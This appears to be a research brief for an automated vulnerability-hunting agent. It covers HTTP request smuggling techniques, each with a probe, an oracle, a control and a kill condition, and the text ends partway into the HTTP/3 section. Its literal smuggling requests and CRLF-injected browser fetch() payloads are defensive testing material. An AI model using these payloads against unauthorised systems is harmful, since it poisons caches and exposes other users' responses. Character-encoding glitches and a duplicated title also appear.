# HTTP-layer exploitation & detection - research brief (2024-2026)

Merged from four sequentially-written parts; each part carries its own evidence tier labels.

# HTTP-layer exploitation & detection â€” research brief (2024-2026)

Written for the Metis hunting agent: each technique is a row with **probe / oracle / positive control / kill**, source URL and date. The reader writes an HTTP request immediately after reading, so every probe is given as literal bytes or literal header syntax.

Scope: request smuggling (incl. HTTP/3), header/CRLF injection, Host header, cache poisoning + deception, CORS, CSRF. Out of scope (backlog): HTTP/2 Rapid Reset-style DoS, WebSocket framing bugs, TLS-layer attacks.

Evidence discipline used throughout:

- **VERIFIED** â€” stated in a primary source fetched during this run (vendor advisory, RFC, framework doc, or the researcher's own write-up). URL is on the row.
- **INFERRED** â€” follows from verified sources plus protocol reasoning, but no single page states it. Labelled inline.
- **UNVERIFIED** â€” could not be sourced in this run. Never presented as a finding; the row says what would settle it.

Access date for all vendor documentation: **2026-11-27**. Where a doc shows its own "last updated" date, that date is given instead.

---

## 0. How to read a row (mapping to the recipe schema)

`metis/skills/vulnerabilities/recipes/*.yaml` encodes `where:` entries as `situation / mistake / probe / kill{mechanism, observation, control, basis}`. The blocks below carry the same information in the same order, so a row can be lifted mechanically:

| Recipe field | Present in each block as |
|---|---|
| `situation` | heading + one-line "Situation" |
| `mistake` | "Mistake" â€” the specific disagreement, never "input not validated" |
| `probe` | **Probe** â€” literal bytes or literal header syntax, with framing-preservation notes |
| `kill.mechanism` | **Kill mechanism** â€” the defensive property whose presence means *no finding* |
| `kill.observation` | **Oracle**, split into "vulnerable" and "absent" so the differ has both sides |
| `kill.control` | **Positive control** â€” proof the probe can see the flaw at all |
| `kill.basis` | **Source** â€” URL + publication date |

Two conventions decide the false-positive rate:

1. **A timeout is not an oracle.** Every timing probe is paired with a *controlled follow-up request carrying a unique marker on the same connection*. The marker is the oracle; the delay only says "worth looking".
2. **Never let a smuggled prefix reach a real user.** Â§1.6 defines the self-victim protocol: the "victim" request is always the tester's own, on the tester's own connection, with a marker, and the prefix is always `GET /<random>` (safe method, no state change).

---

## 1. Request smuggling

### 1.1 Framing model â€” the four length interpretations

Kettle's 2025 framing (VERIFIED, [HTTP/1.1 must die](https://portswigger.net/research/http1-must-die), 2025-08-06, upd. 2025-10-17): every desync is a disagreement between four ways of stating where a message ends â€” `CL` (Content-Length), `TE` (Transfer-Encoding), `0` (implicit zero: no body-length header means no body), `H2` (the HTTP/2 frame length). All named classes are pairs:

| Class | Front end believes | Back end believes | Notes |
|---|---|---|---|
| CL.TE | CL | TE | classic; WAF-fingerprinted since ~2021 |
| TE.CL | TE | CL | classic |
| TE.TE | TE (one spelling) | TE (another spelling) | obfuscation-dependent |
| CL.0 | CL (sends a body) | 0 (ignores the body) | needs an origin that ignores request bodies |
| 0.CL | 0 (forwards header block only) | CL (waits for a body) | deadlocks unless an early-response gadget exists |
| H2.CL | H2 frame length | CL (injected in the downgraded h1 request) | requires a downgrading front end |
| H2.TE | H2 frame length | TE (injected) | requires a downgrading front end |
| H2.0 | H2 | 0 | h2 equivalent of CL.0 |
| TE.TR | TE (chunked ends at `0\r\n\r\n`) | TE + trailer fields merged into headers | "trailing headers"; see SM-09 |

Two facts make the class permanent and shape 2025-2026 detection (VERIFIED, same paper): HTTP/1.1 has no request delimiter on the socket, and most CDNs still speak HTTP/1.1 **upstream** even when they speak HTTP/2 to the browser. Kettle lists upstream-HTTP/2 support in HAProxy, F5 BIG-IP, Google Cloud, Imperva, Apache (experimental) and Cloudflare (internally HTTP/1), and **not available** in nginx, Akamai, CloudFront and Fastly.

### 1.2 Detection strategy that still works in 2026

The naive probes are dead as *detectors* because edges now recognise them. Kettle is explicit (VERIFIED, same paper): the classic obfuscated-`Transfer-Encoding` CL.TE probe "will probably fail even if your target is actually vulnerable" because (a) WAFs regex-block obfuscated TE and request-looking bodies, (b) the `/robots.txt` gadget does not exist on every target, (c) some targets have a server-side race that makes it unreliable; and "the alternative, timeout-based detection strategy â€¦ is also heavily fingerprinted and blocked by WAFs."

What replaced it, in order of yield:

1. **Parser-discrepancy scanning (V-H / H-V).** Send the same request four ways â€” normal header, `Xost:` (masked name), ` Host:` (leading space before the name), omitted â€” and look for a response no normal request can produce. A masked-header-only response proves the hops disagree about which bytes are a header name. Kettle's own example: `Host: foo/bar` â†’ `400` with `Server: awselb/2.0`; `Xost: foo/bar` â†’ `200` with no `Server` header (VERIFIED). Tooling: HTTP Request Smuggler v3.0, `0cl-find-offset` Turbo Intruder script.
2. **Expect-header desync** (SM-10) â€” 2025's highest-yield probe, root of three named CVEs.
3. **Chunk-extension / chunk-size parsing discrepancies** (SM-03) â€” root of CVE-2025-55315 and CVE-2025-66373.
4. **CRLF-powered request splitting via a proxy's own path handling** (Section 2) â€” turns a header injection into a first-class desync (Stacey 2026).

### 1.3 The rows

#### SM-01 â€” CL.TE (front end CL, back end TE)

**Situation.** CDN/LB/reverse proxy terminates HTTP/1.1 and re-forwards HTTP/1.1 to an origin.
**Mistake.** Front end frames the body with `Content-Length`; the origin honours `Transfer-Encoding: chunked`, so bytes after the declared body begin the next request on the pooled connection.

**Probe** (framing preserved; `\r\n` literal, no client-side normalisation):

```
POST / HTTP/1.1
Host: TARGET
Content-Length: 4
Transfer-Encoding: chunked
Connection: keep-alive

5c
GPOST / HTTP/1.1
Host: TARGET
Content-Length: 15

x=1
0


```

`Content-Length: 4` covers only the chunk-size line `5c\r\n`; the origin reads chunk size `0x5c` and waits for bytes the front end never sends. Timing arm: drop the smuggled request, keep only `5c\r\n`, wait 10-30 s.

**Oracle (vulnerable).** Either (a) the response is delayed 10-30 s then `504`/`400`, or (b) the truncated smuggled request is completed by the *next* request on the same connection: send `GET /<marker> HTTP/1.1` immediately after, and the origin answers the smuggled `GPOST` (`405`/`501` for an unsupported method) before answering the marker.
**Oracle (absent).** Probe returns `400`/`501` at the edge, latency inside the recorded baseline band (mean + 3Ïƒ of 3 pre-probes), connection closed, and a follow-up `GET /<marker>` on the same connection returns its own `200` echoing the marker.

**Positive control.** On the same route, the TE.CL-shaped pair (SM-02) must produce the stall, proving the timing oracle registers a framing disagreement at all. If both pairs are fast and clean, the route is either normalising or not re-forwarding HTTP/1.1 â€” record `INCONCLUSIVE`, not "secure".

**Kill mechanism.** The edge re-frames every message to a single length authority before forwarding: RFC 9112 Â§6.3 says a message with both `Transfer-Encoding` and `Content-Length` "ought to be handled as an error", and an intermediary that forwards anyway must remove `Content-Length` first. Observation of the kill: probe answered `400` by the edge with a body naming the header conflict, or answered `200` with the marker echoed by the follow-up and `Connection: close`.

**Source.** RFC 9112 Â§6.3 (2022-06) â€” [rfc-editor.org/rfc/rfc9112.html#section-6.3](https://www.rfc-editor.org/rfc/rfc9112.html#section-6.3); probe shape and modern failure modes â€” [portswigger.net/research/http1-must-die](https://portswigger.net/research/http1-must-die), 2025-08-06.

---

#### SM-02 â€” TE.CL (front end TE, back end CL)

**Situation.** As SM-01, opposite authority order.
**Mistake.** Front end de-chunks and forwards; origin uses `Content-Length`, so trailing bytes of the chunked body are re-read as a new request.

**Probe.**

```
POST / HTTP/1.1
Host: TARGET
Content-Length: 6
Transfer-Encoding: chunked
Connection: keep-alive

0

G
```

The front end (TE) sees a complete zero-length chunked body and forwards it; the origin (CL=6) has 4 bytes (`0\r\n\r\n`) and waits for 2 more, which the next request supplies.

**Oracle (vulnerable).** 10-30 s stall, or the next request's first two bytes are eaten and the follow-up returns `400` instead of the marker page.
**Oracle (absent).** Immediate `400` from the edge; or the follow-up `GET /<marker>` returns `200` with the marker and the response `Content-Length` matches the pre-probe baseline byte-for-byte.

**Positive control.** SM-01's stall on the same route. Note the asymmetry: TE.CL needs the *front end* to de-chunk, so a front end that forwards chunked verbatim never shows it. If SM-01 stalls and SM-02 does not, the front end is CL-authoritative (CL.TE candidate), not TE-authoritative. That asymmetry is the differential, not a defect in the probe.

**Kill mechanism.** Front end rejects `Transfer-Encoding` from clients entirely (many CDNs normalise to `Content-Length` upstream), or the origin treats a `0`-length chunk followed by bytes as a protocol error and closes. Observation: probe gets `400`, connection closes, and W-02 (an intentionally malformed chunk) also gets `400` â€” proving the edge parses chunks rather than passing them through.

**Source.** RFC 9112 Â§6.3; PortSwigger Academy request-smuggling TE.CL labs (accessed 2026-11-27) â€” [portswigger.net/web-security/request-smuggling](https://portswigger.net/web-security/request-smuggling).

---

#### SM-03 â€” TE.TE obfuscation families

**Situation.** Both hops accept chunked but disagree about a *spelling* of the header.
**Mistake.** One parser is lenient about a token it should reject, so it falls back to `Content-Length` (or implicit zero) while the other still sees chunked.

**Probe.** One header variant per request, each inside the SM-01 body shape. Variant list from the 2025-2026 literature:

| Variant | Literal header | Status |
|---|---|---|
| space before value | `Transfer-Encoding:  chunked` | legacy; widely blocked |
| space before colon | `Transfer-Encoding : chunked` | Kettle's canonical example (VERIFIED 2025) |
| tab before value | `Transfer-Encoding:\tchunked` | legacy |
| duplicate header | `Transfer-Encoding: chunked` twice, second `identity` | legacy |
| `xchunked` | `Transfer-Encoding: xchunked` | legacy, WAF-regexed |
| bare semicolon chunk extension | `5;\r\n` instead of `5\r\n` (size line ends with `;`, no extension name) | **live 2025**, Imperva 2025-08-21 |
| newline inside chunk extension | `5;x\nzz\r\n` â€” Kestrel treats `\n` as part of the extension, the proxy as a line terminator | **CVE-2025-55315** |
| chunk size mismatch | declared chunk size â‰  actual chunk bytes, edge forwards the surplus | **CVE-2025-66373** |

**Oracle (vulnerable).** Exactly one variant produces the SM-01 timing/response-swap signature while its un-obfuscated twin does not. The differential *between variants* is the finding: it localises which hop owns which spelling.
**Oracle (absent).** All variants return the same `400`/`501` with a framing error and the connection closes; latency flat.

**Positive control.** The un-obfuscated chunked SM-01 pair. If that pair stalls on this route, a variant returning a *fast 400* is an edge refusal, not "no desync"; if it does not stall, the obfuscation arm proves nothing â€” record `INCONCLUSIVE`.

**Kill mechanism.** Strict TE parsing at the edge: value exactly `chunked` (case-insensitive, no leading whitespace, single list element), duplicated TE rejected, unknown coding answered `501` (RFC 9112 Â§6.1). Observation: every variant is refused before the origin, and the refusal is *identical* across variants â€” variant-specific behaviour is the tell that one hop is lenient.

**Source.** [portswigger.net/research/http1-must-die](https://portswigger.net/research/http1-must-die) 2025-08-06 (space-before-colon; obfuscation ceiling); [imperva.com/blog/smuggling-requests-with-chunked-extensions-a-new-http-desync-trick](https://www.imperva.com/blog/smuggling-requests-with-chunked-extensions-a-new-http-desync-trick) 2025-08-21 (bare semicolon); [praetorian.com/advisories/aspnet-core-kestrel-request-smuggling](https://www.praetorian.com/advisories/aspnet-core-kestrel-request-smuggling) 2026-04-29 (CVE-2025-55315); [akamai.com/blog/security/cve-2025-66373-http-request-smuggling-chunked-body-size](https://www.akamai.com/blog/security/cve-2025-66373-http-request-smuggling-chunked-body-size) 2025-12-02 (size mismatch).

---

#### SM-04 â€” CL.0 (origin ignores the request body)

**Situation.** Static-file routes, redirectors, auth endpoints, or any handler that answers without reading the declared body.
**Mistake.** Front end honours `Content-Length` and forwards the body; the origin answers from the header block and never consumes the body, so the body is parsed as the next request.

**Probe.** Needs no TE at all â€” which is why it survives WAFs (Kettle recommends CL.0 over TE.CL "wherever possible as it's much less likely to get blocked by a WAF", VERIFIED 2025):

```
POST /<static-or-redirect-route> HTTP/1.1
Host: TARGET
Content-Length: 34
Connection: keep-alive

GET /<marker> HTTP/1.1
X-Pad: y
```

Follow immediately, same connection, with `GET /<marker> HTTP/1.1` + `Host: TARGET`.

**Oracle (vulnerable).** The follow-up is not the marker page: it is a `400`, or a body belonging to the smuggled route, or the smuggled GET is served *twice* (once as body-eaten prefix, once as follow-up). Kettle's PoC shape (VERIFIED): `GET /style.css` + `Foo: bar` + ` Content-Length: 23` (leading space hides CL from the front end) then `GET /404`, yielding `200` for the CSS and `404` for the next request.
**Oracle (absent).** Follow-up returns `200` with the unique marker, first response's byte count equals the route baseline, and a second follow-up with a *different* marker also returns its own body.

**Positive control.** The same pair with `Content-Length` larger than the body: the follow-up must then stall or return the previous response. That proves the accounting detects an unconsumed body. If neither the matched nor the oversized pair moves, the route is not a CL.0 candidate (the front end probably buffers whole bodies).

**Kill mechanism.** The origin consumes the declared body on every request path (no early-response gadget), or the front end rejects bodies on bodyless methods (`GET`/`HEAD`/`OPTIONS`). Observation: two successive marker requests on the same connection each return their own body, and the first response contains no fragment of the follow-up request.

**Source.** [portswigger.net/research/http1-must-die](https://portswigger.net/research/http1-must-die) 2025-08-06 (CL.0 preference; V-Hâ†’CL.0 example; "reject requests that have a body if the method doesn't require one"); [portswigger.net/web-security/request-smuggling/advanced/request-tunnelling](https://portswigger.net/web-security/request-smuggling/advanced/request-tunnelling) (accessed 2026-11-27) for the HEAD over-read that makes blind cases visible.

---

#### SM-05 â€” 0.CL (front end sees no length, back end sees one)

**Situation.** A parser discrepancy hides `Content-Length` from the front end (leading space, masked header name, obsolete line folding, duplicate header).
**Mistake.** Front end believes there is no body and forwards only the header block; the origin sees `Content-Length: N` and waits for N bytes only the *next* request can supply â€” usually a deadlock.

**Probe** (Kettle's shape, VERIFIED):

```
GET /<early-response-gadget> HTTP/1.1
Host: TARGET
Content-Length:
7
GET /<marker> HTTP/1.1
X: y
```

Note the newline *inside* the CL value: the front end does not recognise the header, the origin parses `7` after folding.

**Oracle (vulnerable).** Without a gadget: `504`/timeout on the first request and the *next* request on that socket returning `400` (the origin parsed the follow-up as body). With a gadget: the first response returns immediately and the follow-up's first 7 bytes are eaten â€” controllable proof is a `302` whose `Location` reflects the truncated path, e.g. Kettle's `/Logon?ReturnUrl=%2f<marker>`.
**Oracle (absent).** Both requests complete normally, the follow-up returns its own marker, and the first response arrives inside the latency band (no 504).

**Positive control.** A deliberate `Content-Length: 1` with a two-request pipeline must produce the `400` on the second request â€” proof the origin counts bytes. Kettle's gadget set, in order of preference (VERIFIED): nginx static file (responds before body), IIS reserved device name `/con` (responds before body and leaves the connection open), server-level redirects. Apache was not exploitable in his testing because it closes on error.

**Kill mechanism.** Front end normalises or rejects the malformed CL (RFC 9112 Â§2.2 requires whitespace-preceded lines be rejected or consumed), or the origin refuses `GET` with a body. Observation: malformed-CL request returns `400` at the edge naming the header, and the control pipeline (CL=1) also returns `400` â€” i.e. the origin counts.

**Source.** [portswigger.net/research/http1-must-die](https://portswigger.net/research/http1-must-die) 2025-08-06 (Â§"The 0.CL deadlock", `/con` gadget, `0cl-find-offset`, public Academy lab); RFC 9112 Â§2.2.

---

#### SM-06 â€” H2.CL / H2.TE (downgrade with injected framing)

**Situation.** Browser-to-edge is HTTP/2; edge-to-origin is HTTP/1.1 (the default at most CDNs â€” see 1.1).
**Mistake.** A `content-length` or `transfer-encoding` supplied as a *regular* HTTP/2 header is copied into the downgraded HTTP/1.1 request instead of being dropped, so the origin frames by a value the front end never used.

**Probe.** Requires a raw h2 client that emits the header verbatim (hyper-h2, nghttp2, custom frame writer). The stock h2 client in the toolchain rewrites `content-length` to the DATA length and drops `transfer-encoding`; using it produces a false negative. Two requests:

```
:method POST   :path /   :authority TARGET   :scheme https
content-length: 0                      <- regular header, not pseudo
[DATA frame: 24 bytes "GET /<marker> HTTP/1.1\r\nX: y"]


:method POST   :path /   :authority TARGET   :scheme https
transfer-encoding: chunked
[DATA frame: 5\r\nx=y\r\n0\r\n\r\n]
```

**Oracle (vulnerable).** H2.CL: a `200` whose connection then desyncs â€” the next request on the h2 connection or the origin pool returns the smuggled route. H2.TE: the origin's log/behaviour shows a chunked body the edge did not frame; a follow-up marker request is mis-served. Downgrade tell (VERIFIED, Kettle): the injected header appears in the HTTP/1.1 request the origin logs while the edge's own view had no such header.
**Oracle (absent).** `RST_STREAM` with `PROTOCOL_ERROR`, or `GOAWAY`, no response body, and the injected `transfer-encoding` absent from the origin's request log.

**Positive control.** The same h2 request with `content-length` equal to the DATA payload length must return `200` and the origin must log the body. That proves the gateway forwards h2 bodies and the probe's framing is correct; without it a reset proves nothing.

**Kill mechanism.** The HTTP/2â†’HTTP/1.1 gateway derives length from DATA frames only and rejects or strips `content-length`/`transfer-encoding` as regular headers (RFC 9113 Â§8.1: `content-length` must equal the DATA payload; Â§8.2.2: connection-specific fields including `transfer-encoding` must not be used in HTTP/2). Observation: reset with `PROTOCOL_ERROR`, plus an origin log with no injected header.

**Source.** RFC 9113 Â§8.1/Â§8.2.2; [portswigger.net/research/http1-must-die](https://portswigger.net/research/http1-must-die) 2025-08-06 (H2.TE bypass of AWS Desync Guardian; H2.0 Cloudflare case); [portswigger.net/web-security/request-smuggling](https://portswigger.net/web-security/request-smuggling) (H2.CL / H2.TE labs, accessed 2026-11-27).

---

#### SM-07 â€” H2.0 (h2 front end, origin ignores body)

**Situation.** HTTP/2 edge, origin that answers without reading DATA (static assets, redirectors).
**Mistake.** Same as CL.0 with the h2 frame length as the "CL" authority: the edge forwards the DATA payload, the origin never consumes it.

**Probe.** One h2 request whose DATA frame contains a complete HTTP/1.1 request, `:method POST`, `content-length` matching the DATA length (so no H2.CL error), targeting a route that responds early.

**Oracle (vulnerable).** The next request on the same h2 stream/connection receives the smuggled response, or a `400` from the leftover bytes. Kettle's Cloudflare case is canonical (VERIFIED): `GET /assets/icon.png` (h2) with a body containing `GET /assets HTTP/1.1` + `Host: psres.net`, then `GET /` (h2) returned `302 Location: https://psres.net/assets/` with `Cf-Cache-Status: HIT` â€” the desync happened *inside* Cloudflare's infrastructure and poisoned a shared cache entry.
**Oracle (absent).** Every h2 request on the connection gets its own response; the origin log shows the DATA payload as body, not as a new request.

**Positive control.** A CL.0 probe (SM-04) on the equivalent h1 route. If CL.0 desyncs and H2.0 does not, the h2 path is genuinely safe rather than unobserved.

**Kill mechanism.** The h2 edge forwards DATA as body and the origin consumes it (no early response), or the edge refuses bodies on bodyless pseudo-methods. Observation: two marker requests on the same h2 connection each return their own body, and no response carries a foreign `Location`.

**Source.** [portswigger.net/research/http1-must-die](https://portswigger.net/research/http1-must-die) 2025-08-06 (24M-site Cloudflare H2.0 case; patched within hours; $7,000).

---

#### SM-08 â€” h2c upgrade ("hidden HTTP/2")

**Situation.** Edge terminates TLS and forwards to an origin supporting HTTP/2 cleartext upgrade; or the edge forwards `Upgrade`/`Connection` blindly.
**Mistake.** After `101 Switching Protocols` the proxy stops parsing and becomes a TCP tunnel, so HTTP/2 multiplexing reaches the origin past every edge ACL.

**Probe.**

```
GET / HTTP/1.1
Host: TARGET
Upgrade: h2c
HTTP2-Settings: AAMAAABkAARAAAAAAAIAAAAA
Connection: Upgrade, HTTP2-Settings
```

Then, on `101`, speak h2 on the same socket and request a path the edge blocks (e.g. `/admin`, an internal config path).

**Oracle (vulnerable).** `101 Switching Protocols` from the edge, then h2 frames answered by the origin for a path the edge would refuse over h1. Bishop Fox's demo used nginx with `proxy_set_header Upgrade $http_upgrade; proxy_set_header Connection $http_connection;` and `deny all` on `/flag`; the tunnel returned the flag.
**Oracle (absent).** `400`/`426`, or `101` never arrives, or the h2 request for the blocked path is answered by the *edge* with its ACL response.

**Positive control.** The same blocked path over plain h1 must be refused. If h1 is not refused, the ACL is not in play and the h2 test proves nothing.

**Kill mechanism.** The edge only permits `Upgrade: websocket` (the documented Bishop Fox remediation), or strips `HTTP2-Settings` and does not forward `Connection: Upgrade`. Observation: probe returns `400`, and the forwarded request's `Connection` header is `close`/absent.

**Source.** [bishopfox.com/blog/h2c-smuggling-request](https://bishopfox.com/blog/h2c-smuggling-request) 2020-09-08 (still canonical; RFC 7540 Â§3.2.1 requires `HTTP2-Settings` not be forwarded); RFC 9113 Â§3.2.

---

#### SM-09 â€” TE.TR ("trailing headers" merged into the header block)

**Situation.** A proxy or origin that de-chunks and merges trailer fields into request headers.
**Mistake.** A trailer named `Content-Length`, `Host`, `Cookie`, `X-Forwarded-For` or `Transfer-Encoding` is treated as a real header by the component that merges trailers, while the front end already framed the message without it.

**Probe** (CVE-2025-53628 PoC, VERIFIED):

```
GET / HTTP/1.1
Host: TARGET
Transfer-Encoding: chunked
Connection: keep-alive

0
Content-Length: 10
Host: internal.local
X-Forwarded-For: 1.1.1.1
X-Real-Ip: 1.1.1.1


```

The `0` terminates the chunked body; everything after it is trailer fields. A merging implementation (cpp-httplib â‰¤ 0.22.0) returns them as request headers.

**Oracle (vulnerable).** A reflection endpoint or the origin log shows the trailer-supplied `Host`/`Content-Length`/`X-Forwarded-For` as if they were request headers; consequence is a boundary shift (a smuggled body after the trailers) or an ACL bypass via `X-Forwarded-For`.
**Oracle (absent).** Trailers are dropped or exposed separately; the reflected header set is identical with and without the trailer block.

**Positive control.** The same request with a *benign* trailer (`X-Trailer-Test: 1`). If the benign trailer is also invisible, the target does not merge trailers and the row closes on non-merge, not on safety.

**Kill mechanism.** RFC 9112 Â§7.1.2: a recipient "MUST NOT merge a received trailer field into the header section unless its corresponding header field definition explicitly permits and instructs how the trailer field value can be safely merged". Observation: the benign trailer is absent from reflected headers and the `Content-Length` trailer does not change the next request's framing.

**Source.** RFC 9112 Â§7.1.2 (2022-06); [GHSA-j6p8-779x-p5pw / CVE-2025-53628](https://github.com/yhirose/cpp-httplib/security/advisories/GHSA-j6p8-779x-p5pw) 2025-07-10 (CVSS 6.3; fixed 0.23.0); [MDN Trailer](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Trailer) 2025-07-04.

---

#### SM-10 â€” Expect-based desync (vanilla and obfuscated)

**Situation.** Any hop that implements `Expect: 100-continue` â€” which is most of them, badly.
**Mistake.** The front end forwards headers, sees a non-`100` final response from the origin, and forgets it still owes the origin a body; or it honours `100-continue` itself and then mis-frames the body. Either way the body stays on the socket.

**Probe** (Kettle's T-Mobile shape, VERIFIED â€” 0.CL via vanilla Expect):

```
GET /logout HTTP/1.1
Host: TARGET
Expect: 100-continue
Content-Length: 291
```

then, same connection, the "victim" request. Obfuscated variant that widened the population (GitLab h1.sec.gitlab.net, Netlify CDN, Akamai):

```
GET / HTTP/1.1
Host: TARGET
Content-Length: 686
Expect: y 100-continue
```

**Oracle (vulnerable).** First request returns immediately (`404`/`200`), and the *second* request on the connection is answered with the smuggled route or a `400`; with a redirect gadget the second response's `Location` points at the attacker host (Kettle: `Location: https://psres.net/â€¦`, $12,000 T-Mobile, $7,000 GitLab).
**Oracle (absent).** First request either stalls waiting for the body (correct 100-continue) or returns `417 Expectation Failed`; the follow-up always returns its own marker.

**Positive control.** `Expect: asdf` must yield `417` (Stacey uses this as the injection oracle for the same header). If `417` never appears, the hop does not parse `Expect` and the desync arm is unobservable.

**Kill mechanism.** The edge handles `100-continue` itself and never forwards `Expect`, or forwards it only after buffering the whole body. Observation: `Expect: asdf` is answered `417` *by the edge* and the request is not forwarded; the follow-up marker is clean.

**Source.** [portswigger.net/research/http1-must-die](https://portswigger.net/research/http1-must-die) 2025-08-06 (Â§"Expect-based desync attacks"; four case studies; **CVE-2025-32094** = Akamai OPTIONS + obsolete line folding + Expect â€” [Akamai advisory](https://www.akamai.com/newsroom/security-advisories/cve-2025-32094-http-request-smuggling) 2025-08-06); [portswigger.net/research/crlf-powered-desync-attacks](https://portswigger.net/research/crlf-powered-desync-attacks) 2026-08-05 (`Expect: asdf` â†’ `417`); ATS "unread Expect body framed as a new request" â€” [CVE-2025-55702](https://trafficserver.apache.org/security-2026-10.html).

---

#### SM-11 â€” Response queue poisoning (RQP)

**Situation.** A connection pool shared across users (any CDNâ†’origin hop that reuses sockets).
**Mistake.** Two complete requests are smuggled so the origin emits two responses for one client request; the front end's response queue shifts by one and subsequent users receive somebody else's response.

**Probe.** Smuggle **two** complete requests, then issue a normal request and inspect whether the response corresponds to it:

```
POST / HTTP/1.1
Host: TARGET
Content-Length: 0
Transfer-Encoding: chunked

0

GET /<marker-A> HTTP/1.1
Host: TARGET

GET /<marker-B> HTTP/1.1
Host: TARGET
```

**Oracle (vulnerable).** The response to the *next* request does not match its own marker â€” it is `marker-A`, `marker-B`, or a `302`/`401` belonging to another route. Repeating gives a rotating, non-correlated stream.
**Oracle (absent).** Every response matches its request marker, for at least 10 consecutive requests on the same connection.

**Positive control.** On a known-vulnerable lab pair (or your own HAProxy/nginx rig with `http-reuse always`), the same sequence must return a mismatched response within ~20 requests. Without that, a clean run is `INCONCLUSIVE`.

**Kill mechanism.** No upstream connection reuse across client requests â€” fresh upstream socket per request, or `Connection: close`, or per-client affinity. Observation: response headers show no reuse (`Connection: close`, or a new upstream connection id per request), and 10 consecutive marker requests all match.

**Source.** [portswigger.net/web-security/request-smuggling](https://portswigger.net/web-security/request-smuggling) (RQP section, accessed 2026-11-27); [portswigger.net/research/crlf-powered-desync-attacks](https://portswigger.net/research/crlf-powered-desync-attacks) 2026-08-05 (RQP via request splitting; RQP *inside* a CDN's own infrastructure).

> **Safety.** RQP is the one technique here that reliably harms third parties: once the queue shifts you receive other users' responses. Do **not** run it on production. Lab replica only, or target-owner authorisation plus a canary account, and abort on the first foreign response. A single foreign response is already a reportable incident, not a "proof".

---

#### SM-12 â€” Request tunnelling (not smuggling)

**Situation.** A hop that does not reuse upstream connections but *does* let a smuggled request through and over-reads the response.
**Mistake.** Two responses arrive for one request; the second is nested in the first body. Cross-user impact is absent by construction.

**Probe.** Inner request after a `HEAD` to a resource with a larger `Content-Length`, or with `Expect: 100-continue` (Stacey's nginx trick: nginx sees an unexpected `100 Continue`, treats the response as having no length, and reads until the socket empties):

```
GET /<marker-a> HTTP/1.1
Host: TARGET
Connection: keep-alive
Expect: 100-continue

TRACE /<marker-b> HTTP/1.1
X: x
```

**Oracle (vulnerable).** One HTTP/1.1 response whose body contains a second complete HTTP/1.1 response (visible `HTTP/1.1 200` / `405` inline). In HTTP/2 this is unambiguous: a stream body containing an HTTP/1 response.
**Oracle (absent).** One request, one response, body byte-identical to baseline.

**Positive control.** `HEAD` to a long static file with an inner `GET` should over-read; if the front end reads exactly `Content-Length` bytes, tunnelling is blind and needs the `Range`/`HEAD` combination to become visible (Stacey's `Range: bytes=1-650` gadget).

**Kill mechanism.** The front end reads exactly `Content-Length` bytes from the origin and discards the rest (blind tunnelling) **and** the response is never cached. Observation: no nested response, no cache entry created by the probe URL.

**Source.** [portswigger.net/web-security/request-smuggling/advanced/request-tunnelling](https://portswigger.net/web-security/request-smuggling/advanced/request-tunnelling) (accessed 2026-11-27); [portswigger.net/research/crlf-powered-desync-attacks](https://portswigger.net/research/crlf-powered-desync-attacks) 2026-08-05 (non-blind tunnelling via `HEAD`+`Range`, ACL bypass on a car manufacturer).

> **Filing rule.** Tunnelling with no cache and no connection reuse must be filed at *execution* severity only, never as "cross-user smuggling". The recipe gate already encodes this; the research row states it so the agent does not over-claim.

---

#### SM-13 â€” Client-side desync (CSD) and browser-powered desync

**Situation.** The *browser* is the front end: a per-connection server-side desync triggered by a fetch the browser itself can send.
**Mistake.** The origin answers before reading the body (CL.0), or splits on CRLF in a path, and the browser's own connection is poisoned â€” no proxy needed.

**Probe.** Browser-context fetch whose URL path carries the second request:

```js
fetch("https://TARGET/%20HTTP/1.1%0d%0aHost:%20TARGET%0d%0a%0d%0aGET%20/%20HTTP/1.1%0d%0aFoo:%20bar", {method:"GET"})
```

and the CRLF-powered CL.TE variant (Stacey, VERIFIED):

```js
fetch("https://TARGET/%20HTTP/1.1%0d%0aTransfer-Encoding:%20chunked%0d%0aFoo:%20bar", {
  method: "POST",
  body: "0\r\n\r\nTRACE / HTTP/1.1\r\nX: x"
})
```

**Oracle (vulnerable).** The browser's *next* navigation on the same connection receives the smuggled response; with a `HEAD` gadget the smuggled body appears inside a later response. Kettle's original CSD test is a `fetch` to a static path with a `Content-Length` body, then a normal navigation returning the smuggled route.
**Oracle (absent).** The next navigation returns its own page; the fetch response body equals the baseline for that path.

**Positive control.** The same-origin `fetch` with a benign body (`x=y`) must return the baseline. And the server-side CL.0 probe (SM-04) on the same route must desync from a raw client â€” if the raw client cannot, the browser cannot either.

**Kill mechanism.** The origin consumes the declared body on every route (no early-response gadget), or the front end strips `\r`/`\n` from the path and rejects bodies on `GET`. Observation: the CRLF-path fetch returns `400` (not `200`), and the following navigation returns its own page.

**Source.** [portswigger.net/research/crlf-powered-desync-attacks](https://portswigger.net/research/crlf-powered-desync-attacks) 2026-08-05 (browser-powered CRLF desync, worms, connection-locked and IP-locked variants, `window.open` + `location` to force connection reuse); [portswigger.net/web-security/request-smuggling](https://portswigger.net/web-security/request-smuggling) (CSD topic, accessed 2026-11-27).

---

#### SM-14 â€” Pause-based desync

**Situation.** A server that reads the header block and dispatches before the body arrives, with a client that can pause mid-body.
**Mistake.** The origin treats the pause as end-of-request and answers; the rest of the body is then read as a new request.

**Probe.** Send headers + a partial body, pause beyond the origin's body-read timeout, then send the rest of the body containing a second request. Client-side variant uses `fetch` with a `ReadableStream` body that stalls.

**Oracle (vulnerable).** A response arrives *during* the pause; after resuming, the follow-up request is mis-served.
**Oracle (absent).** No response until the body completes; follow-up is clean.

**Positive control.** Measure the timeout first with a benign partial body and no smuggled content â€” if no response arrives at any pause length, the origin buffers and the row is not testable.

**Kill mechanism.** The origin buffers the full body before dispatch, or the front end enforces a body-read deadline shorter than any client pause and closes. Observation: no interim response at 2Ã— the measured timeout, and the connection closes on the partial body (`408`).

**Source.** [portswigger.net/web-security/request-smuggling](https://portswigger.net/web-security/request-smuggling) (pause-based desync section, accessed 2026-11-27). The exact timeout numbers are **UNVERIFIED** â€” measure them per target.

---

#### SM-15 â€” HTTP/3 and QUIC

Three distinct things live here; only (a) is a demonstrated cross-user primitive.

**(a) H3â†’H1 translation desync â€” CVE-2026-33555 (VERIFIED, concrete).** HAProxy with `USE_QUIC=1` accepts a QUIC `STREAM` frame with **zero payload and FIN set** (frame type byte `0x0d`), forwards `Content-Length: N` to the backend with zero body bytes, and returns the connection to the pool. The next user's request loses its first N bytes as the "missing body".

